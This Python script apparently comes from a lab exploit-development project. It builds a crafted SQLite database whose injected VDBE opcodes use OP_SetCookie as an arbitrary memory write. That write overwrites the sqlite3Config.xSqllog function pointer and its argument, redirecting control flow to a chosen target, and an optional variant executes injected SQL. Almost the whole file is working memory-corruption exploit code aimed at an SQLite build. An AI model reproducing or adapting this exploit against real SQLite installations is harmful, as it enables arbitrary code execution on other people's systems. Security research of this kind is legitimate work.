#!/usr/bin/env python3
"""exp_sqllog.py - lab demo of the xSqllog hook (SQLITE_CONFIG_SQLLOG).

One VACUUM main INTO (READONLY, same path as backupd) with the *dynamic* SQL
payload montage (agents/jop-firstfree/gen_ff.py, 901-byte VdbeOp payload that
overwrites the aOp of the hijacked 8-opcode Vdbe, resumed at pc=4):

  slots 0..7  trampoline OP_Goto(8)
  slot  8     OP_SetCookie P1=2 P2=301 P3=bswap32(T-36)   pivot aData low32 -> T-36
  slots 9..  OP_SetCookie P1=2 P2=<dword> ...             write the xSqllog window
              dwords 4,5 = xSqllog   (function pointer, 64 bits)
              dwords 6,7 = pSqllogArg (first argument, 64 bits)
  last       OP_Halt P1=0                                 -> rc == SQLITE_OK
                -> sqlite3VdbeReset -> vdbeInvokeSqllog
                -> xSqllog(pSqllogArg, db, zExpanded, 1)

T is the REAL &sqlite3Config.xLog of the lab binary (non-PIE, fixed); the
window is the one of the Apple 27.3 layout: xLog +0x00, pLogArg +0x08,
xSqllog +0x10, pSqllogArg +0x18 (the lab binary is built with
-DSQLITE_ENABLE_SQLLOG).  xLog / pLogArg are left untouched (NULL).
"""
import argparse, os, shutil, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

ARG_DEFAULT = 0x1122334455667788


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def make_payload(T, xsqllog, pArg, halt_rc=0, halt_p2=0, dword_vals=None):
    """Build the 901-byte payload.  Window dwords (index i -> T + 4*i):
        4,5 : xSqllog    (64 bits: low, high)
        6,7 : pSqllogArg (64 bits: low, high)
       Only these 4 dwords are written (xLog / pLogArg stay 0).
       halt_rc: P1 of the final OP_Halt (0 = SQLITE_OK -> vdbeInvokeSqllog)."""
    dwords = {}
    dwords[4] = xsqllog & 0xffffffff
    dwords[5] = xsqllog >> 32
    dwords[6] = pArg & 0xffffffff
    dwords[7] = pArg >> 32
    if dword_vals:
        dwords.update(dword_vals)
    order = [7, 6, 5, 4]
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for i in order:
        ops.append(op('SetCookie', p1=2, p2=i, p3=bswap32(dwords[i])))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), dwords, order


def run(tag='s1', arg=ARG_DEFAULT, halt_rc=0, halt_p2=0, xsqllog=None, dump=True,
        trace=1, quiet=False):
    pa = common.probe()
    T = pa['xlog']
    assert pa['plogarg'] == T + 8, (hex(pa['plogarg']), hex(T))
    assert pa['xsqllog'] == T + 0x10, (hex(pa['xsqllog']), hex(T))
    assert pa['psqllogarg'] == T + 0x18, (hex(pa['psqllogarg']), hex(T))
    target = pa['target'] if xsqllog is None else xsqllog
    assert (T >> 32) == 0 and (target >> 32) == 0, 'lab binary must be non-PIE (high32 0)'
    pay, dwords, order = make_payload(T, target, arg, halt_rc=halt_rc, halt_p2=halt_p2)
    ok, est, out = check_framing(pay)
    if not quiet:
        print('T(&sqlite3Config.xLog)=%#x xSqllog=%#x pSqllogArg=%#x target=%#x arg=%#x'
              % (T, pa['xsqllog'], pa['psqllogarg'], target, arg))
        print('dwords=%s order=%s nops_total=%d (trampoline 8 + %d + Halt) framing=%s est=%d outlen=%d'
              % ({k: hex(v) for k, v in dwords.items()}, order, 8 + 1 + len(order) + 1,
                 1 + len(order), ok, est, len(out)))
    if not ok:
        print('WARNING: framing of the payload as built is NOT transparent')

    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    ddir = os.path.join(common.WORK, 'dump_%s' % tag)
    if os.path.isdir(ddir):
        shutil.rmtree(ddir)
    if dump:
        os.makedirs(ddir, exist_ok=True)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SQLLOG_TRACE=str(trace), NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    if dump:
        env['NB_SQLLOG_DUMP'] = '1'
        env['NB_SQLLOG_DIR'] = ddir
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('=== %s exit=%d' % (tag, p.returncode))
        keys = ('NBSQL_TRACE', 'NBSQL_HOOK', 'NBSQL_SUMMARY', 'NBXLOG_GADGET', 'NBXLOG_SUMMARY',
                'NBSEGV ', 'VACUUM main INTO')
        for l in (p.stdout + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:320])
    return p, pa, ok



def make_payload_sqlexec(T, xsqllog, pArg, sql_text, halt_rc=0, halt_p2=0):
    """Payload that (a) writes xSqllog/pSqllogArg in sqlite3Config and (b) runs
    OP_SqlExec with P4.z pointing to a writable copy of sql_text placed by
    SetCookie in nb_sql_text (static buffer of the lab binary).  OP_SqlExec
    calls sqlite3_exec(db, sql_text, ...): each statement is prepared, stepped
    and finalized -> sqlite3VdbeReset -> vdbeInvokeSqllog ->
    xSqllog(pSqllogArg, db, zExpanded, 1).  Then OP_Halt."""
    pa = common.probe()
    buf = pa['sql_text']
    assert buf & 3 == 0, hex(buf)
    sb = bytes(sql_text, 'ascii') + b'\x00'
    n4 = (len(sb) + 3) // 4
    sb = sb.ljust(n4 * 4, b'\x00')
    dwords = {}
    dwords[4] = xsqllog & 0xffffffff
    dwords[5] = xsqllog >> 32
    dwords[6] = pArg & 0xffffffff
    dwords[7] = pArg >> 32
    order = [7, 6, 5, 4]
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for i in order:
        ops.append(op('SetCookie', p1=2, p2=i, p3=bswap32(dwords[i])))
    for k in range(n4):
        off = buf + 4 * k
        diff = off - T
        assert diff % 4 == 0
        p2 = diff // 4
        assert -2**31 <= p2 < 2**31
        w = int.from_bytes(sb[4*k:4*k+4], 'little')
        ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
    ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=buf))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), dwords, order


def run_sql(tag='e1', sql_text='SELECT 1', arg=ARG_DEFAULT, halt_rc=0, halt_p2=0,
            xsqllog=None, dump=True, trace=1, quiet=False):
    pa = common.probe()
    T = pa['xlog']
    assert pa['xsqllog'] == T + 0x10 and pa['psqllogarg'] == T + 0x18
    target = pa['target'] if xsqllog is None else xsqllog
    pay, dwords, order = make_payload_sqlexec(T, target, arg, sql_text,
                                              halt_rc=halt_rc, halt_p2=halt_p2)
    ok, est, out = check_framing(pay)
    if not quiet:
        print('T=%#x target=%#x arg=%#x buf=%#x sql=%r' % (T, target, arg, pa['sql_text'], sql_text))
        print('framing=%s est=%d outlen=%d' % (ok, est, len(out)))
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    ddir = os.path.join(common.WORK, 'dump_%s' % tag)
    if os.path.isdir(ddir):
        shutil.rmtree(ddir)
    if dump:
        os.makedirs(ddir, exist_ok=True)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SQLLOG_TRACE=str(trace), NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    if dump:
        env['NB_SQLLOG_DUMP'] = '1'
        env['NB_SQLLOG_DIR'] = ddir
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('=== %s exit=%d' % (tag, p.returncode))
        keys = ('NBSQL_TRACE', 'NBSQL_HOOK', 'NBSQL_SUMMARY', 'NBSEGV ', 'VACUUM main INTO')
        for l in (p.stdout + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:320])
    return p, pa, ok


def summarize(tag):
    """Extract the key facts of a run from its logs (for scripted repeats)."""
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    d = {'exit_segv': 'NBSEGV ' in err}
    for l in (out + '\n' + err).splitlines():
        if l.startswith('NBSQL_SUMMARY'):
            for k in ('hits', 'by0', 'by1', 'by2', 'last_arg', 'min_len', 'max_len'):
                d[k] = l.split(k + '=')[1].split()[0]
        if l.startswith('NBSQL_HOOK'):
            d.setdefault('hooks', []).append(l)
        if l.startswith('VACUUM main INTO'):
            d['vacuum'] = l
    return d


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('tag', nargs='?', default='s1')
    ap.add_argument('--arg', type=lambda x: int(x, 0), default=ARG_DEFAULT)
    ap.add_argument('--halt-rc', type=int, default=0)
    ap.add_argument('--halt-p2', type=int, default=0)
    ap.add_argument('--repeat', type=int, default=1)
    ap.add_argument('--no-dump', action='store_true')
    ap.add_argument('--sql', default=None, help='use OP_SqlExec payload with this SQL text')
    a = ap.parse_args()
    if a.repeat > 1:
        res = []
        for k in range(a.repeat):
            tag = '%s_r%02d' % (a.tag, k)
            p, pa, ok = run(tag=tag, arg=a.arg, halt_rc=a.halt_rc, halt_p2=a.halt_p2,
                            dump=False, trace=0, quiet=True)
            d = summarize(tag)
            res.append(d)
            print('%s exit=%d ok=%s hits=%s by0=%s by1=%s by2=%s segv=%s'
                  % (tag, p.returncode, ok, d.get('hits'), d.get('by0'), d.get('by1'),
                     d.get('by2'), d.get('exit_segv')))
        good = sum(1 for d in res if d.get('hits') and int(d['hits']) > 0)
        print('SUMMARY %d/%d runs with xSqllog hook called' % (good, len(res)))
    elif a.sql is not None:
        run_sql(tag=a.tag, sql_text=a.sql, arg=a.arg, halt_rc=a.halt_rc, halt_p2=a.halt_p2,
                dump=not a.no_dump)
    else:
        run(tag=a.tag, arg=a.arg, halt_rc=a.halt_rc, halt_p2=a.halt_p2, dump=not a.no_dump)
